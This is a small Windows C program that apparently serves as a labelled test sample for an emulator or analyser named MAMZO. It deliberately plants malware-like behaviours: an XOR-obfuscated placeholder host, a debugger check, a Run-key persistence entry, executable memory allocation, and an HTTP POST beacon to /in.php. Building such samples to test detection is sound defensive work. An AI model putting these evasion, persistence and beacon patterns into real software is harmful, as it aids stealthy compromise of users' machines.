/* Harmless test program for MAMZO, made to be emulated, not run. Planted: hidden host (XOR 0x37), debugger check, mutex,
   user and computer name, a value in the current user's Run key, write+execute memory in its own process, one HTTP request. */
#include <windows.h>
#include <wininet.h>
static volatile unsigned char hidden[] = { 0x47,0x5b,0x56,0x59,0x43,0x52,0x53,0x19,0x52,0x4f,0x56,0x5a,0x47,0x5b,0x52,0x37 };
int main(void) {
    char host[sizeof hidden], name[256]; DWORD n = sizeof name; HKEY k;
    for (unsigned i = 0; i < sizeof hidden; i++) host[i] = hidden[i] ^ 0x37;
    if (IsDebuggerPresent()) return 1;
    CreateMutexA(0, 0, "Global\\MAMZO_PLANTED");
    GetComputerNameA(name, &n); n = sizeof name; GetUserNameA(name, &n);
    if (!RegOpenKeyExA(HKEY_CURRENT_USER, "Software\\Microsoft\\Windows\\CurrentVersion\\Run", 0, KEY_SET_VALUE, &k)) {
        RegSetValueExA(k, "MamzoPlanted", 0, REG_SZ, (const BYTE *)"C:\\planted.exe", 15); RegCloseKey(k); }
    VirtualAlloc(0, 4096, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
    HINTERNET s = InternetOpenA("planted-agent", 0, 0, 0, 0);
    HINTERNET c = InternetConnectA(s, host, 8080, 0, 0, INTERNET_SERVICE_HTTP, 0, 0);
    HINTERNET r = HttpOpenRequestA(c, "POST", "/in.php", 0, 0, 0, 0, 0);
    HttpSendRequestA(r, 0, 0, 0, 0);
    return 0;
}
